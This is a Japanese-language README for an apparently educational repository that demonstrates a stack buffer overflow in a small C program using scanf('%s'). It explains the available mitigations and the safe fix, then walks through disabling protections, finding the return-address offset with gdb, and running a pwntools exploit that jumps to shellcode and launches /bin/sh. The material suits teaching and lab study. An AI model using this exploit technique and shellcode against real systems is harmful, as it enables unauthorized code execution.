# hello-exploit

> **このリポジトリは、自分で管理する環境での学習・検証のみを目的としています。**
> ここで扱う手法を他者のシステムに対して使用しないでください。

## 必要なツール（Ubuntu 26.04 で確認）

実践編（gdb によるオフセット特定 〜 `exploit.py` での `/bin/sh` 起動）を再現するには、以下をインストールしてください。

```bash
sudo apt update
sudo apt install -y \
  build-essential gdb \
  python3-pwntools \
  checksec \
  python3-ropgadget
```

- **build-essential / gdb** … ビルドとデバッグ（オフセット特定）に使用。
- **python3-pwntools** … `exploit.py` の中核（`ELF` / `ROP` / `process` / ソケット相当の I/O を肩代わり）。
- **checksec** … バイナリの保護状況（Canary / NX / PIE / RELRO）を一覧表示。
- **python3-ropgadget** … `ROPgadget` コマンド。ROP ガジェット探索に使用。

> 任意: `pwndbg`（GDB 拡張）や `one_gadget`（`gem install one_gadget`）があるとさらに楽になります。

## 脆弱な `scanf` は本当に脆弱なのか？

### この hello.c について

まずは題材となるプログラムを見てみましょう。

```c
#include <stdio.h>

int main(void)
{
    char buf[256];

    /* 幅指定なし: 256 バイトを超える入力でスタックバッファオーバーフローする */
    while (scanf("%s", buf) == 1) {
        printf("%s\n", buf);
    }

    return 0;
}
```

標準入力から空白区切りで単語を読み取り、そのまま標準出力に echo するだけの小さなプログラムです。
ビルドして動かすと、たとえば次のように振る舞います。

```console
$ make
$ echo "hello world" | ./hello
hello
world
```

### どこが「脆弱」なのか

問題は `scanf("%s", buf)` の一行です。

`%s` 変換は **空白（スペース・タブ・改行）が現れるまで** 入力を読み続け、読み取った内容を `buf` に書き込みます。
しかし `buf` のサイズは 256 バイトしかありません。`scanf` 側には「何バイトまで書いてよいか」という情報がまったく渡っていないため、
257 バイト以上の連続した文字列を流し込むと、`buf` の領域を超えてスタック上の隣接領域を上書きしてしまいます。
これがいわゆる **スタックバッファオーバーフロー** です。

```console
$ python3 -c 'print("A" * 5000)' | ./hello
```

このように `buf` のサイズを大きく超える入力を与えると、保存されているリターンアドレスなどが破壊され、
古典的には「攻撃者が用意した任意のコードへ実行を奪う（任意コード実行）」ことが原理的に可能になります。
CWE で言えば [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html) に該当する、教科書どおりの欠陥です。

### 正しい書き方

`scanf` を使うなら、変換指定に **フィールド幅** を付けてバッファサイズを超えないようにします。

```c
/* buf[256] に対して、終端 '\0' のぶんを残して最大 255 文字まで */
while (scanf("%255s", buf) == 1) {
    printf("%s\n", buf);
}
```

あるいは `fgets()` のように、読み込む最大バイト数を引数で明示する API を使うほうが安全です。

### ……で、「本当に」脆弱なのか？

ここからが本題です。
「`scanf("%s")` は危険」というのは正しいのですが、**「だから今すぐ任意コード実行できる」とは限りません**。
現代のコンパイラと OS は、こうしたバッファオーバーフローを *悪用しにくく* するための多層的な緩和策を備えているからです。

代表的なものを挙げます。

- **スタックカナリア（Stack Canary / Stack Smashing Protector）**
  関数のリターンアドレス手前に「カナリア」と呼ばれる秘密の値を置き、関数から戻る直前にそれが書き換わっていないか検査します。
  オーバーフローでリターンアドレスを上書きすると途中のカナリアも壊れるため、`*** stack smashing detected ***` で
  プログラムが**異常終了**し、乗っ取りに至る前に止まります。

- **NX bit / DEP（実行不可スタック）**
  スタックやヒープのメモリページに実行権限を与えません。
  たとえバッファに機械語を流し込めても、そこへジャンプした瞬間にクラッシュします（昔ながらの「シェルコードをスタックに置いて実行」は通用しません）。

- **ASLR（アドレス空間配置のランダム化）**
  スタック・ヒープ・共有ライブラリなどの配置アドレスを実行のたびにランダム化します。
  攻撃者は「飛び先のアドレス」を決め打ちできなくなります。

- **FORTIFY_SOURCE / コンパイラ警告**
  `_FORTIFY_SOURCE` やコンパイラの静的検査は、サイズの分かる危険な使い方を検出・置換しようとします。

つまり、同じ脆弱なソースコードでも、**ビルドオプションと実行環境次第で「クラッシュするだけ」にも「乗っ取られる」にもなり得る**のです。
「脆弱なコード」と「実際に悪用可能なコード」は別物であり、その差を埋めている（あるいは埋めきれていない）のがこれらの緩和策、というわけです。

### 自分の環境で確かめてみる

このリポジトリの目的は、その差を**手を動かして観察する**ことです。
まずは現在の環境でどの緩和策が効いているかを確認してみましょう。

```console
# どんな保護付きでビルドされたか（checksec があれば）
$ checksec --file=./hello

# カナリアが有効かどうかは、巨大入力でどう死ぬかでも分かる
$ python3 -c 'print("A" * 5000)' | ./hello
*** stack smashing detected ***: terminated
Aborted (core dumped)
```

緩和策を**意図的に外す**と挙動がどう変わるかも比較できます（教育・検証目的のみ）。

```console
# カナリア無効・実行可能スタック・最適化なしでビルド
$ cc -fno-stack-protector -z execstack -O0 -g -o hello_vuln hello.c

# ASLR を一時的に無効化して実行（検証用。要 root、システム全体に影響）
$ setarch $(uname -m) -R ./hello_vuln
```

このように条件を 1 つずつ変えていくことで、「`scanf("%s")` は脆弱だが、悪用可能かどうかは緩和策との綱引きで決まる」という
セキュリティの実際を体感するのが、このリポジトリのねらいです。

> **注意:** ここで扱う手法は、自分が管理する環境・学習目的に限定してください。
> 緩和策の無効化（特にシステム全体の ASLR 無効化など）はセキュリティを著しく下げるため、検証後は必ず元に戻してください。

### 実践: gdb でオフセットを探し、exploit.py で /bin/sh を起動する

ここからは緩和策を外したバイナリ `hello_vuln` を相手に、**実際に手を動かして** `/bin/sh` を起動するまでを
1 ステップずつ追います。以下のログはこのリポジトリの環境（Ubuntu 26.04 / glibc / GCC 15）で実際に取得したものです。

#### ステップ 0: 脆弱バイナリをビルドして保護状況を確認する

```console
$ make hello_vuln
cc -fno-stack-protector -no-pie -z execstack -O0 -g -o hello_vuln hello.c

$ checksec --file=./hello_vuln
RELRO         STACK CANARY      NX            PIE
Partial RELRO No canary found   NX disabled   No PIE
```

ねらいどおり **カナリア無し / NX 無効（スタックが実行可能）/ PIE 無効（アドレス固定）** です。
3 つの緩和策が同時に外れているので、もっとも素直な「スタックにシェルコードを置いて実行」が成立します。
（通常の `make`（= `hello`）はカナリアも NX も PIE も有効なので、同じ手は通りません。「本当に脆弱か」は、まさにこの差です。）

#### ステップ 1: gdb でオフセットを特定する

リターンアドレスを上書きするまで何バイト必要かを、**循環パターン (cyclic)** で一発特定します。
`a-z` だけのパターンなら空白を含まず、`scanf("%s")` で途中で切れません。

```console
# 重複しない循環パターンを 600 バイト生成
$ python3 -c 'from pwn import *; open("pattern.txt","wb").write(cyclic(600))'

# gdb でクラッシュさせ、ret 直前に [rsp] へ積まれた「戻りアドレス」を見る
$ gdb -q -batch \
    -ex 'run < pattern.txt' \
    -ex 'printf "RIP=%#lx\n", $rip' \
    -ex 'x/gx $rsp' \
    ./hello_vuln
...
Program received signal SIGSEGV, Segmentation fault.
0x000000000040119f in main () at hello.c:13      # main の `ret` 命令
RIP=0x40119f
0x7fffffffdf28: 0x6361617263616171               # ret が飛ぼうとした値
```

`ret` 命令の地点でクラッシュし、スタックトップ `[rsp]` には循環パターンの一部 `0x6361617263616171` が載っています。
この値を `cyclic` に逆引きさせれば、戻りアドレスまでの距離が分かります。

```console
$ python3 -c 'from pwn import *; print(cyclic_find(0x6361617263616171 & 0xffffffff))'
264
```

**オフセット = 264 バイト**。内訳は `buf[256]` + 保存された RBP の 8 バイト = 264 で、その直後が戻りアドレスです。

#### ステップ 2: 攻略方針 ― `jmp rsp` でシェルコードへ飛ぶ

NX が無効なので、スタックに置いたシェルコードをそのまま実行できます。問題は **シェルコードのアドレスをどう知るか**。
ふつうはスタックアドレスのリークが要りますが、ここでは古典的なテクニックで回避します。

> main が `ret` を実行した直後、`RSP` は「戻りアドレスの 1 つ後ろ」＝**シェルコードを置いた場所**を指している。
> だから戻りアドレスを libc 内の **`jmp rsp` ガジェット**にすれば、`RSP` が指す先（シェルコード）へジャンプできる。

```
[ 'A' × 264 ] [ jmp rsp のアドレス(8B) ] [ シェルコード... ]
   buf+RBP        ↑ ret がここを読む        ↑ ret 後の RSP はここを指す
```

`jmp rsp`（バイト列 `ff e4`）は libc に存在します。ASLR を無効化すれば libc ベースは固定なので、
`exploit.py` 内で `/proc/<pid>/maps` から得たベースに加算して実アドレスを得ます。

```console
$ ROPgadget --binary /usr/lib/x86_64-linux-gnu/libc.so.6 | grep ': jmp rsp$'
0x00000000000de5aa : jmp rsp
```

##### `scanf("%s")` 由来の制約

ペイロードは `scanf("%s")` が読む 1 トークンなので、**空白バイト**
（`0x09 0x0a 0x0b 0x0c 0x0d 0x20`）を 1 つでも含むとそこで切れてしまいます。これは 2 か所に効きます。

1. **`jmp rsp` のアドレス** … 空白バイトを含むガジェットは使えない。`exploit.py` は候補を走査し、空白を含まないものを選ぶ。
2. **シェルコード（特にコマンド文字列）** … スペース `0x20` が使えない。
   そこでコマンドのスペースはシェルの `${IFS}`（内部フィールド区切り＝既定で空白）で代用する。
   例: `echo${IFS}PWNED` は `echo PWNED` と等価。

#### ステップ 3: exploit.py で実際に `/bin/sh` を起動する

組み立てを全部担うのが [`exploit.py`](./exploit.py) です。要点は次のとおり。

```python
io = process("./hello_vuln", aslr=False)   # リークが無いので検証用に ASLR 無効化
libc = io.libc                              # /proc/<pid>/maps から自動リベース
jmp_rsp = find_jmp_rsp(libc)                # 空白を含まない jmp rsp を選ぶ

# /bin/sh -c "<コマンド>" を起動するシェルコード（スペースは ${IFS} で回避）
shellcode = asm(shellcraft.execve("/bin/sh",
                 ["/bin/sh", "-c", "id;hostname;echo${IFS}PWNED_BY_HELLO_EXPLOIT"], 0))

payload = flat(b"A" * 264, p64(jmp_rsp), shellcode)
io.sendline(payload)
io.shutdown("send")            # EOF で while ループを抜け、main が ret → jmp rsp → シェルコード
```

実行すると、起動した `/bin/sh` が埋め込んだコマンドを実行し、その出力が返ってきます。

```console
$ python3 exploit.py
[*] libc base = 0x155555200000
[*] jmp rsp   = 0x1555552de5aa
[*] payload len = 453
[+] 起動した /bin/sh の出力:
    uid=1000(takano32) gid=1000(takano32) groups=1000(takano32),4(adm),24(cdrom),...
    atom
    PWNED_BY_HELLO_EXPLOIT
```

`uid=...`（`id`）と `atom`（`hostname`）が返り、最後に `PWNED_BY_HELLO_EXPLOIT` が表示されました。
**`scanf("%s")` のバッファオーバーフロー経由で `/bin/sh` を起動し、任意コマンドを実行できた**ことになります。

> **なぜ「対話シェル」ではなくコマンド埋め込みなのか**
> `hello.c` は `while (scanf(...) == 1)` のループで、抜けるには **EOF** が要ります。
> EOF を送るとプロセスの標準入力も閉じるため、`system("/bin/sh")` のような対話シェルは即終了してしまいます。
> そこで `/bin/sh -c "<コマンド>"` を `execve` し、標準入力に依存しない形で実行結果を可視化しています。

#### 緩和策ごとの「効きめ」まとめ

| 緩和策 | 何を防ぐか | 攻撃側の対抗手段 |
| --- | --- | --- |
| Stack Canary | リターンアドレス書き換えの検知 | カナリア値をリークして同じ値で埋める |
| NX / DEP | スタック上のコード実行 | ret2libc / ROP で既存コードを再利用 |
| ASLR | アドレス決め打ち | アドレスリーク → ベース逆算、または部分上書き |
| PIE | コード領域の固定配置 | コードアドレスのリークが追加で必要 |
| Full RELRO | GOT 上書き | GOT が読み取り専用化、別の手口へ |

この表のとおり、**1 つの緩和策はたいてい単独で破れます**。
逆に言えば、複数を組み合わせて「リークの口」を塞ぐことが防御側の要点になります。
`hello.c` の echo は、まさにその「リークの口」になりかねない、という視点でもう一度ソースを眺めてみてください。

## ビルドと実行

```console
$ make            # hello をビルド（保護あり・通常ビルド）
$ ./hello         # 標準入力から読み取って echo
$ make hello_vuln # 検証用の脆弱バイナリ（カナリア無効・NX無効・PIE無効）
$ python3 exploit.py   # hello_vuln を攻略し /bin/sh を起動
$ make clean      # 生成物を削除
```

- `hello` … 通常ビルド。緩和策が有効で、上記のエクスプロイトは通りません。
- `hello_vuln` … 緩和策を外した検証用。`exploit.py` の標的。
- `exploit.py` … gdb で特定したオフセット (264) を使い、`jmp rsp` + シェルコードで `/bin/sh -c` を起動します。

## 参考リンク

- [CWE-787: Out-of-bounds Write](https://cwe.mitre.org/data/definitions/787.html)
- [CWE-120: Buffer Copy without Checking Size of Input](https://cwe.mitre.org/data/definitions/120.html)
- [pwntools](https://docs.pwntools.com/)
- [ROPgadget](https://github.com/JonathanSalwan/ROPgadget) / [ropper](https://github.com/sashs/Ropper)
- [pwndbg](https://github.com/pwndbg/pwndbg) — GDB 拡張

> **再掲の注意:** 本リポジトリのエクスプロイト手法は、自分が所有・管理する環境での学習および検証に限って使用してください。
